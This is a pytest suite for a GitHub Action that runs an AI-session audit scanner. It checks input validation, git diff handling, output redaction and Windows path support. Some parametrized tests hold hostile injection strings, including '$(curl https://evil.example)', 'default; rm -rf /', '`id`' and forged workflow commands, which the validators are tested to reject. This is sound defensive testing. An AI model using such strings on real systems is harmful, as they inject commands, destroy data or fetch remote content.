from __future__ import annotations

import importlib.util
import io
import json
import subprocess
import sys
from pathlib import Path

import pytest
import yaml

ROOT = Path(__file__).resolve().parent.parent
SCRIPT = ROOT / "scripts" / "github_action.py"
ACTION = ROOT / "action.yml"
WORKFLOWS = ROOT / ".github" / "workflows"
FIXTURES = ROOT / "tests" / "fixtures"

_spec = importlib.util.spec_from_file_location("agent_soc_github_action", SCRIPT)
action = importlib.util.module_from_spec(_spec)
sys.modules[_spec.name] = action
_spec.loader.exec_module(action)


def completed(cmd, returncode: int = 0, stdout: str | bytes = "", stderr: str = ""):
    return subprocess.CompletedProcess(cmd, returncode, stdout, stderr)


def counts_json(**overrides) -> str:
    payload = {
        "sessions": 1,
        "sessions_without_tool_calls": 0,
        "tool_calls": 2,
        "skipped_files": 0,
        "partial_records": False,
        "incomplete": False,
        "findings": 0,
        "by_severity": {},
    }
    payload.update(overrides)
    return json.dumps(payload)


def outputs(path: Path) -> dict[str, str]:
    return dict(
        line.split("=", 1) for line in path.read_text(encoding="utf-8").splitlines() if line
    )


def git(repo: Path, *args: str) -> None:
    subprocess.run(
        ["git", *args], cwd=repo, check=True, capture_output=True, text=True
    )


@pytest.fixture
def git_repo(tmp_path: Path) -> Path:
    repo = tmp_path / "repo"
    repo.mkdir()
    git(repo, "init", "-q")
    git(repo, "config", "user.email", "test@example.invalid")
    git(repo, "config", "user.name", "Test")
    (repo / "sessions").mkdir()
    (repo / "sessions" / "one.jsonl").write_text("{}\n", encoding="utf-8")
    (repo / "notes.md").write_text("notes\n", encoding="utf-8")
    git(repo, "add", ".")
    git(repo, "commit", "-qm", "first")
    return repo


# --- inputs -----------------------------------------------------------------


def test_input_defaults() -> None:
    inputs = action.parse_inputs({})
    assert inputs.paths == ()
    assert inputs.changed is True
    assert inputs.fail_on == "high"
    assert inputs.strict_coverage is False
    assert inputs.config == ""
    assert inputs.policy_preset == ""


def test_input_paths_are_one_per_line_and_keep_spaces() -> None:
    inputs = action.parse_inputs(
        {"INPUT_PATH": "/tmp/a b/session.jsonl\n\n/tmp/c\n"}
    )
    assert inputs.paths == ("/tmp/a b/session.jsonl", "/tmp/c")


@pytest.mark.parametrize(
    ("env", "message"),
    [
        ({"INPUT_FAIL_ON": "severe"}, "fail-on must be one of"),
        ({"INPUT_MIN_SEVERITY": "urgent"}, "min-severity must be one of"),
        ({"INPUT_CHANGED": "yes"}, "INPUT_CHANGED must be true or false"),
        ({"INPUT_STRICT_COVERAGE": "maybe"}, "INPUT_STRICT_COVERAGE must be true or false"),
    ],
)
def test_input_validation(env: dict[str, str], message: str) -> None:
    with pytest.raises(action.InputError, match=message):
        action.parse_inputs(env)


@pytest.mark.parametrize("preset", ["default", "relaxed", "strict"])
def test_input_policy_preset_accepts_known_values(preset: str) -> None:
    inputs = action.parse_inputs({"INPUT_POLICY_PRESET": preset})
    assert inputs.policy_preset == preset


def test_input_policy_preset_normalizes_case_and_whitespace() -> None:
    inputs = action.parse_inputs({"INPUT_POLICY_PRESET": "  RELAXED  "})
    assert inputs.policy_preset == "relaxed"


@pytest.mark.parametrize(
    "value",
    [
        "unknown",
        "STRICTER",
        "default\n::error::pwned",
        "relaxed\r\n##[error]bad",
        "$(curl https://evil.example)",
        "`id`",
        "default; rm -rf /",
        "strict && echo pwned",
        "::set-output name=x::y",
        "default%0A::warning::bad",
    ],
)
def test_input_policy_preset_rejects_hostile_or_unknown(value: str) -> None:
    with pytest.raises(action.InputError) as exc_info:
        action.parse_inputs({"INPUT_POLICY_PRESET": value})
    message = str(exc_info.value)
    assert message == "policy-preset must be one of default, relaxed, strict"
    # The untrusted value must never appear in the error message.
    assert value not in message
    for fragment in ("::error", "::warning", "##[", "\n", "\r"):
        assert fragment not in message


# --- changed sessions -------------------------------------------------------


def test_session_files_filter() -> None:
    names = [
        "sessions/a.jsonl",
        "sessions/b.JSONL.ZST",
        "opencode.db",
        "backup.sqlite",
        "backup.sqlite3",
        "notes.md",
        "config.json",
    ]
    assert action.session_files(names) == [
        "sessions/a.jsonl",
        "sessions/b.JSONL.ZST",
        "opencode.db",
        "backup.sqlite",
        "backup.sqlite3",
    ]


def test_changed_files_from_git(git_repo: Path) -> None:
    (git_repo / "sessions" / "two.jsonl").write_text("{}\n", encoding="utf-8")
    git(git_repo, "add", ".")
    git(git_repo, "commit", "-qm", "second")
    names = action.changed_files("HEAD^", "HEAD", cwd=str(git_repo))
    assert names == ["sessions/two.jsonl"]
    assert action.session_files(names) == ["sessions/two.jsonl"]


@pytest.mark.parametrize("name", ["한글 session.jsonl", "line\nbreak.jsonl"])
def test_changed_files_preserves_git_paths(git_repo: Path, name: str) -> None:
    if sys.platform == "win32" and "\n" in name:
        pytest.skip("Windows filenames cannot contain line breaks")
    git(git_repo, "config", "core.quotePath", "true")
    (git_repo / name).write_text("{}\n", encoding="utf-8")
    git(git_repo, "add", ".")
    git(git_repo, "commit", "-qm", "add session")
    names = action.changed_files("HEAD^", "HEAD", cwd=str(git_repo))
    assert action.session_files(names) == [name]


def test_changed_files_reports_unusable_history(tmp_path: Path) -> None:
    def run(cmd, **kwargs):
        return completed(cmd, 128, stderr="fatal: bad revision")

    with pytest.raises(action.InputError, match="fetch-depth: 0"):
        action.changed_files("missing", "HEAD", run=run)


@pytest.mark.parametrize("value", ["--output=/tmp/pwned", "-bad", "HEAD^ HEAD", "HEAD\n", ""])
def test_changed_files_rejects_invalid_revision(value: str) -> None:
    calls = []

    def run(cmd, **kwargs):
        calls.append(cmd)
        return completed(cmd, 0, b"")

    with pytest.raises(action.InputError, match="revision is invalid"):
        action.changed_files(value, "HEAD", run=run)
    with pytest.raises(action.InputError, match="revision is invalid"):
        action.changed_files("HEAD", value, run=run)
    assert calls == []


def test_event_base_prefers_pull_request(tmp_path: Path) -> None:
    event = {
        "pull_request": {"base": {"sha": "b" * 40}},
        "before": "c" * 40,
    }
    path = tmp_path / "event.json"
    path.write_text(json.dumps(event), encoding="utf-8")
    assert action.event_base({"GITHUB_EVENT_PATH": str(path)}) == "b" * 40


def test_event_base_uses_push_before_and_ignores_zero(tmp_path: Path) -> None:
    path = tmp_path / "event.json"
    path.write_text(json.dumps({"before": "c" * 40}), encoding="utf-8")
    assert action.event_base({"GITHUB_EVENT_PATH": str(path)}) == "c" * 40
    path.write_text(json.dumps({"before": "0" * 40}), encoding="utf-8")
    assert action.event_base({"GITHUB_EVENT_PATH": str(path)}) == ""
    assert action.event_base({"GITHUB_EVENT_PATH": str(tmp_path / "missing")}) == ""


def test_resolve_base_input_then_event_then_head_parent(tmp_path: Path) -> None:
    inputs = action.Inputs(base="explicit")
    assert action.resolve_base(inputs, {}) == "explicit"

    event = tmp_path / "event.json"
    event.write_text(json.dumps({"before": "c" * 40}), encoding="utf-8")
    assert action.resolve_base(action.Inputs(), {"GITHUB_EVENT_PATH": str(event)}) == "c" * 40

    def run(cmd, **kwargs):
        return completed(cmd, 0)

    assert action.resolve_base(action.Inputs(), {}, run=run) == "HEAD^"

    def missing(cmd, **kwargs):
        return completed(cmd, 128)

    with pytest.raises(action.InputError, match="no base revision"):
        action.resolve_base(action.Inputs(), {}, run=missing)


# --- command and summary ----------------------------------------------------


def test_scan_command_defaults_to_no_config() -> None:
    command = action.scan_command(["a.jsonl"], action.Inputs())
    assert command == [
        "agent-soc",
        "scan",
        "--summary",
        "--fail-on",
        "high",
        "--no-config",
        "--",
        "a.jsonl",
    ]
    assert not any(arg.startswith("--policy-preset") for arg in command)


def test_scan_command_optional_flags() -> None:
    inputs = action.Inputs(
        fail_on="critical",
        min_severity="medium",
        workspace="/work",
        config="policy.toml",
        strict_coverage=True,
    )
    command = action.scan_command(["a.jsonl"], inputs)
    assert "--config=policy.toml" in command
    assert "--no-config" not in command
    assert "--workspace=/work" in command
    assert command[command.index("--min-severity") + 1] == "medium"
    assert "--strict-coverage" in command
    assert command[command.index("--fail-on") + 1] == "critical"


def test_scan_command_includes_policy_preset() -> None:
    command = action.scan_command(["a.jsonl"], action.Inputs(policy_preset="relaxed"))
    assert "--policy-preset=relaxed" in command
    # The preset must not weaken the changed-policy guard.
    assert "--no-config" in command
    assert "--config=" not in " ".join(command)


def test_scan_command_policy_preset_with_config_keeps_cli_precedence_shape() -> None:
    command = action.scan_command(
        ["a.jsonl"], action.Inputs(policy_preset="strict", config="policy.toml")
    )
    assert "--policy-preset=strict" in command
    assert "--config=policy.toml" in command
    # Explicit config is a single source; no discovered-config guard needed/used.
    assert "--no-config" not in command


def test_parse_counts_keeps_only_aggregates() -> None:
    payload = {
        "sessions": 2,
        "sessions_without_tool_calls": 1,
        "tool_calls": 5,
        "findings": 3,
        "incomplete": False,
        "by_severity": {"critical": 1, "high": 2, "path": "/home/secret"},
        "path": "/home/secret/session.jsonl",
        "excerpt": "sk-live-CANARY",
    }
    counts = action.parse_counts(json.dumps(payload))
    text = json.dumps(counts)
    assert "CANARY" not in text
    assert "/home/secret" not in text
    assert counts["sessions"] == 2
    assert counts["by_severity"] == {
        "info": 0,
        "low": 0,
        "medium": 0,
        "high": 2,
        "critical": 1,
    }


def test_parse_counts_invalid_output_is_incomplete() -> None:
    counts = action.parse_counts("not json")
    assert counts == action.empty_counts()
    assert counts["incomplete"] is True


def test_parse_counts_ignores_trailing_non_json() -> None:
    payload = counts_json(sessions=3, tool_calls=9, findings=1, by_severity={"high": 1})
    counts = action.parse_counts(payload + "\n" + "sk-live-CANARY /home/private/session.jsonl")
    assert counts["sessions"] == 3
    assert counts["tool_calls"] == 9
    assert counts["findings"] == 1
    assert counts["by_severity"]["high"] == 1
    assert "CANARY" not in json.dumps(counts)


def test_render_summary_is_aggregate_only() -> None:
    counts = action.parse_counts(
        counts_json(
            sessions=2,
            tool_calls=7,
            findings=3,
            by_severity={"critical": 1, "high": 2},
            skipped_files=1,
            incomplete=True,
        )
    )
    summary = action.render_summary(counts, "high", action.EXIT_FINDINGS)
    assert "| Critical | 1 |" in summary
    assert "| High | 2 |" in summary
    assert "| Fail on | `high` |" in summary
    assert "incomplete (1 skipped file(s))" in summary
    assert "Failed: a finding reached `high`" in summary
    assert "Aggregate counts only" in summary
    assert "session.jsonl" not in summary


# --- entry point ------------------------------------------------------------


def test_main_scans_explicit_path(tmp_path: Path) -> None:
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    env = {
        "INPUT_PATH": "/tmp/sessions/a.jsonl",
        "INPUT_FAIL_ON": "medium",
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
    }
    calls = []

    def run(cmd, **kwargs):
        calls.append(cmd)
        return completed(
            cmd,
            action.EXIT_FINDINGS,
            counts_json(findings=1, by_severity={"high": 1}),
        )

    assert action.main(env=env, run=run, out=io.StringIO(), err=io.StringIO()) == 2
    assert calls == [
        [
            "agent-soc",
            "scan",
            "--summary",
            "--fail-on",
            "medium",
            "--no-config",
            "--",
            "/tmp/sessions/a.jsonl",
        ]
    ]
    values = outputs(output)
    assert values["findings"] == "1"
    assert values["by-severity"] == '{"critical":0,"high":1,"info":0,"low":0,"medium":0}'
    assert values["exit-code"] == "2"
    assert values["coverage"] == "complete"
    assert "Failed: a finding reached `medium`" in summary.read_text()


def test_main_selects_changed_sessions(tmp_path: Path) -> None:
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    env = {
        "INPUT_BASE": "base",
        "GITHUB_SHA": "head",
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
    }
    calls = []

    def run(cmd, **kwargs):
        calls.append(cmd)
        if cmd[0] == "git":
            return completed(cmd, 0, b"sessions/a.jsonl\0README.md\0sessions/b.db\0")
        return completed(cmd, 0, counts_json(sessions=2))

    assert action.main(env=env, run=run, out=io.StringIO(), err=io.StringIO()) == 0
    scan = next(cmd for cmd in calls if cmd[0] == "agent-soc")
    assert "sessions/a.jsonl" in scan
    assert "sessions/b.db" in scan
    assert "README.md" not in scan
    assert outputs(output)["sessions"] == "2"


def test_main_no_changed_sessions(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    baseline = _write_baseline(tmp_path, str(FIXTURES / "claude_code_clean.jsonl"))
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    env = {
        "INPUT_BASE": "base",
        "INPUT_BASELINE": str(baseline),
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
    }
    out = io.StringIO()

    def run(cmd, **kwargs):
        assert cmd[0] == "git"
        return completed(cmd, 0, b"README.md\0")

    assert action.main(env=env, run=run, out=out, err=io.StringIO()) == 0
    assert "nothing to audit" in out.getvalue()
    values = outputs(output)
    assert values["findings"] == "0"
    assert values["sessions"] == "0"
    assert values["coverage"] == "incomplete"
    assert "Passed" in summary.read_text()
    assert "no changed session files; nothing to audit" in summary.read_text()
    assert "applied" not in summary.read_text().lower()
    assert "README.md" not in summary.read_text()


def test_main_requires_path_when_changed_disabled(tmp_path: Path) -> None:
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    err = io.StringIO()
    code = action.main(
        env={
            "INPUT_CHANGED": "false",
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=lambda *args, **kwargs: pytest.fail("must not run"),
        out=io.StringIO(),
        err=err,
    )
    assert code == action.EXIT_ERROR
    assert "path is empty and changed is false" in err.getvalue()
    values = outputs(output)
    assert values["exit-code"] == "1"
    assert values["coverage"] == "incomplete"
    assert "Failed" in summary.read_text()
    assert "applied" not in summary.read_text().lower()


def test_bad_input_after_success_appends_safe_failure(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    env = {
        "GITHUB_WORKSPACE": str(tmp_path),
        "INPUT_PATH": str(FIXTURES / "claude_code_clean.jsonl"),
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
    }
    assert action.main(env=env, run=run_cli) == action.EXIT_OK
    assert outputs(output)["sessions"] == "1"
    previous_output = output.read_text()
    previous_summary = summary.read_text()
    assert "Passed" in previous_summary

    err = io.StringIO()
    code = action.main(
        env={**env, "INPUT_FAIL_ON": "severe\nprivate-marker"},
        run=lambda *args, **kwargs: pytest.fail("must not run"),
        err=err,
    )
    assert code == action.EXIT_ERROR
    assert "fail-on must be one of" in err.getvalue()
    assert output.read_text().startswith(previous_output)
    assert outputs(output) == action.output_values(action.empty_counts(), action.EXIT_ERROR)
    assert summary.read_text().startswith(previous_summary)
    current = summary.read_text()[len(previous_summary):]
    assert "Failed" in current and "(exit 1)" in current
    assert "| Coverage | incomplete |" in current
    assert "| Sessions | 0 |" in current
    assert "private-marker" not in current + output.read_text() + err.getvalue()


def test_main_rejects_bad_policy_preset_without_injection(tmp_path: Path) -> None:
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    err = io.StringIO()
    bad = "strict\n::error::pwned$(whoami)"
    code = action.main(
        env={
            "INPUT_PATH": "sessions/a.jsonl",
            "INPUT_POLICY_PRESET": bad,
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=lambda *args, **kwargs: pytest.fail("must not run"),
        out=io.StringIO(),
        err=err,
    )
    assert code == action.EXIT_ERROR
    assert err.getvalue() == "agent-soc action: policy-preset must be one of default, relaxed, strict\n"
    values = outputs(output)
    assert values == action.output_values(action.empty_counts(), action.EXIT_ERROR)
    assert values["exit-code"] == "1"
    assert values["findings"] == "0"
    summary_text = summary.read_text()
    assert "Failed" in summary_text
    assert "(exit 1)" in summary_text
    assert "pwned" not in summary_text
    assert "::error::" not in summary_text
    assert "$(whoami)" not in summary_text


def test_main_publishes_when_changed_session_discovery_fails(tmp_path: Path) -> None:
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    err = io.StringIO()

    def run(cmd, **kwargs):
        if cmd[0] == "git":
            return completed(cmd, 128, stderr="fatal: bad revision")
        raise AssertionError(cmd)

    code = action.main(
        env={"INPUT_BASE": "missing", "GITHUB_OUTPUT": str(output), "GITHUB_STEP_SUMMARY": str(summary)},
        run=run,
        out=io.StringIO(),
        err=err,
    )
    assert code == action.EXIT_ERROR
    assert "could not compare the base and head revisions" in err.getvalue()
    values = outputs(output)
    assert values["exit-code"] == "1"
    assert values["coverage"] == "incomplete"
    assert values["findings"] == "0"
    assert "Failed" in summary.read_text()
    assert "applied" not in summary.read_text().lower()


def test_main_publishes_when_base_revision_is_missing(tmp_path: Path) -> None:
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    err = io.StringIO()

    def run(cmd, **kwargs):
        return completed(cmd, 128)

    code = action.main(
        env={"GITHUB_OUTPUT": str(output), "GITHUB_STEP_SUMMARY": str(summary)},
        run=run,
        out=io.StringIO(),
        err=err,
    )
    assert code == action.EXIT_ERROR
    assert "no base revision for changed sessions" in err.getvalue()
    values = outputs(output)
    assert values["exit-code"] == "1"
    assert values["coverage"] == "incomplete"
    assert "Failed" in summary.read_text()
    assert "applied" not in summary.read_text().lower()


def test_main_rejects_option_like_base_revision(tmp_path: Path) -> None:
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    err = io.StringIO()
    calls = []

    def run(cmd, **kwargs):
        calls.append(cmd)
        return completed(cmd, 0, b"")

    code = action.main(
        env={"INPUT_BASE": "--output=/tmp/pwned", "GITHUB_OUTPUT": str(output), "GITHUB_STEP_SUMMARY": str(summary)},
        run=run,
        out=io.StringIO(),
        err=err,
    )
    assert code == action.EXIT_ERROR
    assert "base revision is invalid" in err.getvalue()
    assert calls == []
    values = outputs(output)
    assert values["exit-code"] == "1"
    assert "Failed" in summary.read_text()


@pytest.mark.parametrize("inputs", [{}, {"INPUT_BASE": "HEAD^"}, {"INPUT_PATH": "sample.jsonl"}])
def test_launch_error_hides_workspace_and_reports_failure(tmp_path: Path, inputs: dict) -> None:
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    env = {
        **inputs,
        "GITHUB_WORKSPACE": str(tmp_path / "private-canary"),
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
    }
    out, err = io.StringIO(), io.StringIO()
    assert action.main(env=env, out=out, err=err) == action.EXIT_ERROR
    assert outputs(output)["exit-code"] == "1"
    assert outputs(output)["coverage"] == "incomplete"
    assert "Failed" in summary.read_text()
    assert "applied" not in summary.read_text().lower()
    assert "could not start" in err.getvalue()
    assert "private-canary" not in out.getvalue() + err.getvalue() + output.read_text() + summary.read_text()


def test_main_does_not_echo_private_output(tmp_path: Path) -> None:
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    env = {
        "INPUT_PATH": "sessions/a.jsonl",
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
    }
    canary = "sk-live-CANARY /home/private/session.jsonl"
    out = io.StringIO()
    err = io.StringIO()

    def run(cmd, **kwargs):
        return completed(
            cmd,
            action.EXIT_OK,
            counts_json() + "\n" + canary,
            stderr=canary,
        )

    assert action.main(env=env, run=run, out=out, err=err) == 0
    values = outputs(output)
    assert values["sessions"] == "1"
    assert values["tool-calls"] == "2"
    assert values["findings"] == "0"
    assert values["coverage"] == "complete"
    published = out.getvalue() + err.getvalue() + output.read_text() + summary.read_text()
    assert "CANARY" not in published
    assert "/home/private" not in published


def run_cli(cmd, **kwargs):
    if cmd[0] == "agent-soc":
        cmd = [sys.executable, "-m", "agent_soc", *cmd[1:]]
    return subprocess.run(cmd, **kwargs)


@pytest.mark.parametrize("separator", ["\n", "\r\n"])
def test_multiple_literal_paths_match_cli(tmp_path, monkeypatch, separator):
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    names = ["clean session [1].jsonl", "-감사 $HOME;\u2028report.jsonl"]
    for name, fixture in zip(names, ("clean", "suspicious")):
        (tmp_path / name).write_bytes((FIXTURES / f"claude_code_{fixture}.jsonl").read_bytes())

    cli = run_cli(
        ["agent-soc", "scan", "--summary", "--no-config", "--fail-on", "high", "--", *names],
        cwd=tmp_path, capture_output=True, text=True,
    )
    assert cli.returncode == 2
    counts = json.loads(cli.stdout)
    output = tmp_path / "output"
    env = {
        "GITHUB_WORKSPACE": str(tmp_path),
        "GITHUB_OUTPUT": str(output),
        "INPUT_PATH": separator.join([*names, ""]),
    }
    assert action.main(env=env, run=run_cli) == cli.returncode
    values = outputs(output)
    assert int(values["sessions"]) == counts["sessions"] == 2
    assert int(values["tool-calls"]) == counts["tool_calls"]
    assert json.loads(values["by-severity"]) == counts["by_severity"]
    assert values["coverage"] == ("incomplete" if counts["incomplete"] else "complete")


@pytest.mark.parametrize("changed", [True, False])
def test_main_scans_dash_prefixed_session(git_repo: Path, monkeypatch, changed: bool) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    name = "-session.jsonl"
    (git_repo / name).write_bytes((FIXTURES / "claude_code_suspicious.jsonl").read_bytes())
    git(git_repo, "add", ".")
    git(git_repo, "commit", "-qm", "add session")
    output = git_repo / "output"
    env = {"GITHUB_WORKSPACE": str(git_repo), "GITHUB_OUTPUT": str(output)}
    if changed:
        env["INPUT_BASE"] = "HEAD^"
    else:
        env["INPUT_PATH"] = name

    assert action.main(env=env, run=run_cli, out=io.StringIO(), err=io.StringIO()) == 2
    assert outputs(output)["sessions"] == "1"
    assert int(outputs(output)["findings"]) > 0


@pytest.mark.parametrize(
    "fixture, fail_on, expected",
    [("clean", "info", 0), ("suspicious", "critical", 2), ("suspicious", "none", 0)],
)
def test_dash_prefixed_policy_paths_match_cli(tmp_path, monkeypatch, fixture, fail_on, expected):
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    (tmp_path / "-policy.toml").write_text("", encoding="utf-8")
    (tmp_path / "-workspace").mkdir()
    target = str(FIXTURES / f"claude_code_{fixture}.jsonl")
    cli = run_cli(
        ["agent-soc", "scan", "--summary", "--config", "./-policy.toml",
         "--workspace", "./-workspace", "--min-severity", "critical", "--fail-on", fail_on,
         "--", target],
        cwd=tmp_path, capture_output=True, text=True, check=False,
    )
    assert cli.returncode == expected
    counts = json.loads(cli.stdout)
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    env = {
        "GITHUB_WORKSPACE": str(tmp_path),
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
        "INPUT_PATH": target,
        "INPUT_CONFIG": "-policy.toml",
        "INPUT_WORKSPACE": "-workspace",
        "INPUT_MIN_SEVERITY": "critical",
        "INPUT_FAIL_ON": fail_on,
    }
    assert action.main(env=env, run=run_cli) == expected
    values = outputs(output)
    assert values["sessions"] == "1"
    assert values["exit-code"] == str(expected)
    assert json.loads(values["by-severity"]) == counts["by_severity"]
    assert int(values["findings"]) == counts["findings"] == counts["by_severity"]["critical"]
    assert f"| Findings | {counts['findings']} |" in summary.read_text()


@pytest.mark.parametrize(
    ("fixture", "strict", "expected"),
    [("clean", False, 0), ("clean", True, 1), ("suspicious", False, 2), ("suspicious", True, 2)],
)
def test_partial_scan_warns_alongside_gate_result(tmp_path, monkeypatch, fixture, strict, expected):
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    target = tmp_path / "private-canary.jsonl"
    source = FIXTURES / f"claude_code_{fixture}.jsonl"
    target.write_bytes(source.read_bytes() + b"\n{malformed-canary\n")
    summary = tmp_path / "summary"
    output = tmp_path / "output"
    env = {
        "INPUT_PATH": str(target),
        "INPUT_STRICT_COVERAGE": str(strict).lower(),
        "GITHUB_STEP_SUMMARY": str(summary),
        "GITHUB_OUTPUT": str(output),
    }
    log = io.StringIO()
    assert action.main(env=env, run=run_cli, out=log, err=log) == expected
    values = outputs(output)
    assert values["coverage"] == "incomplete"
    assert values["exit-code"] == str(expected)
    assert (int(values["findings"]) > 0) == (fixture == "suspicious")
    text = summary.read_text()
    assert "Incomplete audit: some records could not be parsed" in text
    assert "**Passed**" not in text
    assert "canary" not in text + output.read_text() + log.getvalue()


def test_main_scans_suspicious_fixture_offline(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    env = {
        "INPUT_PATH": str(FIXTURES / "claude_code_suspicious.jsonl"),
        "INPUT_FAIL_ON": "high",
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
    }

    assert action.main(env=env, run=run_cli, out=io.StringIO(), err=io.StringIO()) == 2
    values = outputs(output)
    assert int(values["findings"]) >= 1
    assert values["sessions"] == "1"
    assert values["exit-code"] == "2"
    text = summary.read_text() + output.read_text()
    assert "sk-proj-AbCdEf1234567890XyZ9876543210" not in text
    assert str(FIXTURES) not in text


# --- windows compatibility -------------------------------------------------


def test_session_files_accepts_windows_drive_unc_backslash_paths() -> None:
    names = [
        r"sessions\sub dir\a.jsonl",
        r"C:\repo\sessions\b.JSONL.ZST",
        r"\\fileserver\share\team sessions\c.db",
        r"D:\work\notes.md",
        "mixed/separators\\d.sqlite3",
    ]
    assert action.session_files(names) == [
        r"sessions\sub dir\a.jsonl",
        r"C:\repo\sessions\b.JSONL.ZST",
        r"\\fileserver\share\team sessions\c.db",
        "mixed/separators\\d.sqlite3",
    ]


def test_parse_inputs_preserves_windows_paths_spaces_quotes_and_crlf() -> None:
    inputs = action.parse_inputs(
        {
            "INPUT_PATH": (
                "C:\\Users\\runner\\work repo\\session \"one\".jsonl\r\n"
                "\\\\fileserver\\share\\it's session.db\r\n"
                "\r\n"
                "D:/mixed/separators/session.jsonl\r\n"
            )
        }
    )
    assert inputs.paths == (
        "C:\\Users\\runner\\work repo\\session \"one\".jsonl",
        "\\\\fileserver\\share\\it's session.db",
        "D:/mixed/separators/session.jsonl",
    )


def test_main_scans_windows_style_paths_and_crlf_input(tmp_path: Path) -> None:
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    drive = r"C:\Users\runner\work repo\session.jsonl"
    unc = r"\\fileserver\shares\team session's.db"
    env = {
        "INPUT_PATH": f"{drive}\r\n{unc}\r\n",
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
    }
    calls = []

    def run(cmd, **kwargs):
        calls.append((cmd, kwargs))
        return completed(cmd, 0, counts_json(sessions=2))

    code = action.main(env=env, run=run, out=io.StringIO(), err=io.StringIO())
    assert code == 0
    scan_cmd = calls[0][0]
    assert scan_cmd[-3:] == ["--", drive, unc]
    values = outputs(output)
    assert values["sessions"] == "2"
    assert values["exit-code"] == "0"


def test_main_uses_utf8_encoding_for_scan_subprocess(tmp_path: Path) -> None:
    # Simulate a Windows runner where text-mode subprocess decoding defaults to
    # a non-UTF-8 locale (e.g. cp1252). The scan emits UTF-8 JSON.
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    env = {
        "INPUT_PATH": "session.jsonl",
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
    }
    seen = []

    def run(cmd, **kwargs):
        seen.append(kwargs)
        return completed(cmd, 0, counts_json(sessions=1))

    assert action.main(env=env, run=run, out=io.StringIO(), err=io.StringIO()) == 0
    assert seen
    assert seen[0].get("encoding") == "utf-8"
    assert seen[0].get("errors") == "replace"


def test_main_decodes_utf8_scan_output_under_windows_locale(tmp_path: Path) -> None:
    # Simulate Windows default text decoding (cp1252, strict): bytes that are
    # valid UTF-8 but invalid/ambiguous for cp1252 must not crash the action.
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    env = {
        "INPUT_PATH": "session.jsonl",
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
    }
    # 0x81 is undefined in cp1252; in UTF-8 this is a trailing byte of U+0081.
    payload = (counts_json(sessions=1) + "\n\u0081").encode("utf-8")

    def run(cmd, **kwargs):
        encoding = kwargs.get("encoding") or "cp1252"
        errors = kwargs.get("errors") or "strict"
        stdout = payload.decode(encoding, errors=errors)
        return completed(cmd, action.EXIT_OK, stdout, "")

    code = action.main(env=env, run=run, out=io.StringIO(), err=io.StringIO())
    assert code == action.EXIT_OK
    assert outputs(output)["sessions"] == "1"


def test_resolve_base_uses_utf8_encoding_for_git_probe() -> None:
    seen = []

    def run(cmd, **kwargs):
        seen.append(kwargs)
        return completed(cmd, 0, "ok\n")

    assert action.resolve_base(action.Inputs(), {}, run=run) == "HEAD^"
    assert seen
    assert seen[0].get("encoding") == "utf-8"
    assert seen[0].get("errors") == "replace"


def test_publish_appends_to_existing_crlf_files(tmp_path: Path) -> None:
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    output.write_bytes(b"previous=value\r\n")
    summary.write_bytes(b"## Previous\r\n\r\n- done\r\n")
    action.publish(
        {"GITHUB_OUTPUT": str(output), "GITHUB_STEP_SUMMARY": str(summary)},
        action.empty_counts(),
        "high",
        action.EXIT_OK,
    )
    out_text = output.read_bytes().decode("utf-8")
    summary_text = summary.read_bytes().decode("utf-8")
    assert "previous=value" in out_text
    assert "exit-code=0" in out_text
    assert "## Previous" in summary_text
    assert "agent-soc session audit" in summary_text


def test_main_reports_changed_sessions_with_windows_style_backslash_paths(tmp_path: Path) -> None:
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    env = {
        "INPUT_BASE": "base",
        "GITHUB_SHA": "head",
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
    }
    calls = []

    def run(cmd, **kwargs):
        calls.append(cmd)
        if cmd[0] == "git":
            return completed(
                cmd,
                0,
                b"sessions\\team a\\one.jsonl\0README.md\0\\\\server\\share\\two.db\0",
            )
        return completed(cmd, 0, counts_json(sessions=2))

    assert action.main(env=env, run=run, out=io.StringIO(), err=io.StringIO()) == 0
